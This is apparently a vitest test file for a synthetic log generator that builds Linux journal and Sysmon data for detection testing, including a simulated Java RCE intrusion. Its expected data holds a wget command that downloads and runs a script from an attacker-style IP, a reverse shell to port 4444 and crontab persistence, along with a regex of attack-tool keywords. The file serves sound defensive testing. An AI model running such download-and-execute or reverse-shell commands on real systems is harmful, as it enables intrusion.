/**
 * The inventory server `app-01` (S15): its journal as `journalctl -o json --all` exports
 * it, Sysmon for Linux's events in it, and the `java-app-rce` scenario. Detection on this
 * data is tested with the real engine in `packages/server/test/detection/linux-server.test.ts`.
 */
import { describe, expect, it } from 'vitest';
import { generate } from '../src/generate.js';
import { syslogTimestamp } from '../src/journal.js';
import type { GeneratedLine } from '../src/model.js';
import { LINUX_SERVER_SCENARIOS } from '../src/scenarios-linux.js';

const START_MS = Date.parse('2026-10-20T00:00:00Z');

type Entry = Record<string, string>;

/** The `Data` elements of Sysmon's XML, as a name → value map (values unescaped). */
function sysmonData(xml: string): Record<string, string> {
  const data: Record<string, string> = {};
  for (const [, name, value] of xml.matchAll(/<Data Name="([A-Za-z]+)">([^<]*)<\/Data>/g)) {
    if (name !== undefined && value !== undefined) {
      data[name] = value
        .replaceAll('&lt;', '<')
        .replaceAll('&gt;', '>')
        .replaceAll('&quot;', '"')
        .replaceAll('&amp;', '&');
    }
  }
  return data;
}

function eventId(xml: string): number {
  return Number(/<EventID>(\d+)<\/EventID>/.exec(xml)?.[1]);
}

describe('the journal of app-01', () => {
  const result = generate({ seed: 42, days: 3, startMs: START_MS, small: false });
  const lines = result.lines.filter((l) => l.host === 'app-01');
  const entries = lines.map((line) => ({ line, entry: JSON.parse(line.text) as Entry }));
  const sysmon = entries.filter(({ entry }) => entry.SYSLOG_IDENTIFIER === 'sysmon');

  it('is one journal entry per line, every value text, as journalctl writes them', () => {
    expect(lines.length).toBeGreaterThan(2_500);
    for (const { line, entry } of entries) {
      expect(line.file).toBe('journal');
      for (const value of Object.values(entry)) expect(typeof value).toBe('string');
      expect(Object.keys(entry).slice(0, 4)).toEqual([
        '__CURSOR',
        '__REALTIME_TIMESTAMP',
        '__MONOTONIC_TIMESTAMP',
        '_BOOT_ID',
      ]);
      expect(entry._HOSTNAME).toBe('app-01');
      expect(entry._TRANSPORT).toBe('syslog');
      expect(Number(entry.__REALTIME_TIMESTAMP)).toBeGreaterThanOrEqual(
        Number(entry._SOURCE_REALTIME_TIMESTAMP),
      );
      expect(entry.SYSLOG_TIMESTAMP).toBe(
        syslogTimestamp(Number(entry._SOURCE_REALTIME_TIMESTAMP)),
      );
    }
    // One machine, one boot, and a cursor of its own for every entry.
    expect(new Set(entries.map(({ entry }) => entry._MACHINE_ID)).size).toBe(1);
    expect(new Set(entries.map(({ entry }) => entry._BOOT_ID)).size).toBe(1);
    expect(new Set(entries.map(({ entry }) => entry.__CURSOR)).size).toBe(entries.length);
  });

  it("writes the syslog time as journald keeps it: Lima's local time, with its space", () => {
    expect(syslogTimestamp(Date.parse('2026-10-21T19:03:12.131Z') * 1000)).toBe('Oct 21 14:03:12 ');
    expect(syslogTimestamp(Date.parse('2026-11-01T15:00:00Z') * 1000)).toBe('Nov  1 10:00:00 ');
  });

  it("carries Sysmon for Linux's process, network and file events as sysmon wrote them", () => {
    expect(new Set(sysmon.map(({ entry }) => eventId(entry.MESSAGE ?? '')))).toEqual(
      new Set([1, 3, 11]),
    );
    for (const { line, entry } of sysmon) {
      expect(entry).toMatchObject({ SYSLOG_FACILITY: '1', _COMM: 'sysmon', _UID: '0' });
      expect(entry).not.toHaveProperty('SYSLOG_PID');
      const xml = entry.MESSAGE ?? '';
      expect(xml).toMatch(
        /^<Event><System><Provider Name="Linux-Sysmon" Guid="\{[0-9a-f-]{36}\}"\/>/,
      );
      expect(xml).toContain('<Computer>app-01</Computer>');
      expect(xml.endsWith('</EventData></Event>')).toBe(true);
      // The line is sorted by Sysmon's time of the event.
      const utc = sysmonData(xml).UtcTime ?? '';
      expect(Date.parse(`${utc.replace(' ', 'T')}Z`)).toBe(Math.floor(line.tsUs / 1000));
    }
  });

  it('gives Sysmon GUIDs the machine part of the machine id', () => {
    const machine = entries[0]?.entry._MACHINE_ID?.slice(0, 8);
    for (const { entry } of sysmon) {
      expect(sysmonData(entry.MESSAGE ?? '').ProcessGuid?.slice(1, 9)).toBe(machine);
    }
  });

  it('keeps the background away from what the Linux rules look for', () => {
    const background = sysmon.filter(({ line }) => line.scenario === null);
    expect(background.length).toBeGreaterThan(1_500);
    for (const { entry } of background) {
      const data = sysmonData(entry.MESSAGE ?? '');
      expect(data.CommandLine ?? '', data.CommandLine).not.toMatch(
        /\/tmp\/|curl|wget|\brm\b|find /,
      );
      if (data.DestinationIp !== undefined) expect(data.DestinationIp).toMatch(/^10\.20\./);
    }
  });
});

describe('the java-app-rce scenario', () => {
  const result = generate({ seed: 42, days: 3, startMs: START_MS, small: false });
  const lines = result.lines.filter((l: GeneratedLine) => l.scenario === 'java-app-rce');
  const entries = lines.map((line) => JSON.parse(line.text) as Entry);
  const processes = entries
    .filter((e) => e.SYSLOG_IDENTIFIER === 'sysmon' && eventId(e.MESSAGE ?? '') === 1)
    .map((e) => sysmonData(e.MESSAGE ?? ''));

  it('runs on app-01 as the service account, with ground truth', () => {
    const truth = result.groundTruth.scenarios.find((s) => s.id === 'java-app-rce');
    expect(truth).toMatchObject({
      host: 'app-01',
      techniques: LINUX_SERVER_SCENARIOS[0]?.techniques,
      entities: { ips: ['203.0.113.120'], users: ['inventario'] },
    });
    expect(lines.every((l) => l.host === 'app-01')).toBe(true);
    expect(processes.every((p) => p.User === 'inventario')).toBe(true);
  });

  it('logs the processes the JVM starts with the parent Sysmon for Linux cannot resolve', () => {
    const fromJvm = processes.filter(
      (p) => p.ParentProcessGuid === `{${'0'.repeat(8)}-0000-0000-0000-${'0'.repeat(12)}}`,
    );
    expect(fromJvm.map((p) => p.CommandLine)).toEqual([
      '/bin/sh -c id',
      'id',
      '/bin/sh -c /usr/bin/wget -q -O /tmp/.inv-cache http://203.0.113.120/k.sh; sh /tmp/.inv-cache',
      'sh /tmp/.inv-cache',
    ]);
    for (const p of fromJvm) {
      expect(p).toMatchObject({ ParentImage: '-', ParentCommandLine: '-', ParentUser: '-' });
      // A thread id of the JVM, which is not the JVM's process id.
      expect(Number(p.ParentProcessId)).toBeGreaterThan(2214);
    }
    // What the script and the reverse shell start has a parent Sysmon knows.
    const whoami = processes.find((p) => p.Image === '/usr/bin/whoami');
    expect(whoami).toMatchObject({ ParentImage: '/usr/bin/bash', ParentCommandLine: 'bash -i' });
  });

  it('opens the reverse shell to port 4444 and replaces the crontab', () => {
    const connections = entries
      .filter((e) => e.SYSLOG_IDENTIFIER === 'sysmon' && eventId(e.MESSAGE ?? '') === 3)
      .map((e) => sysmonData(e.MESSAGE ?? ''));
    expect(connections.map((c) => [c.Image, c.DestinationIp, c.DestinationPort])).toEqual([
      ['/usr/bin/wget', '203.0.113.120', '80'],
      ['/usr/bin/bash', '203.0.113.120', '4444'],
    ]);
    const replace = entries.find((e) => e.SYSLOG_IDENTIFIER === 'crontab');
    expect(replace).toMatchObject({
      MESSAGE: '(inventario) REPLACE (inventario)',
      SYSLOG_FACILITY: '9',
      _COMM: 'crontab',
    });
  });

  it('happens on a weekday morning, Lima time, within a few minutes', () => {
    const truth = result.groundTruth.scenarios.find((s) => s.id === 'java-app-rce');
    const start = Date.parse(truth?.start ?? '');
    const end = Date.parse(truth?.end ?? '');
    expect(end - start).toBeLessThan(10 * 60_000);
    const local = new Date(start - 5 * 3_600_000);
    expect(local.getUTCHours()).toBe(11);
    expect([1, 2, 3, 4, 5]).toContain(local.getUTCDay());
  });
});
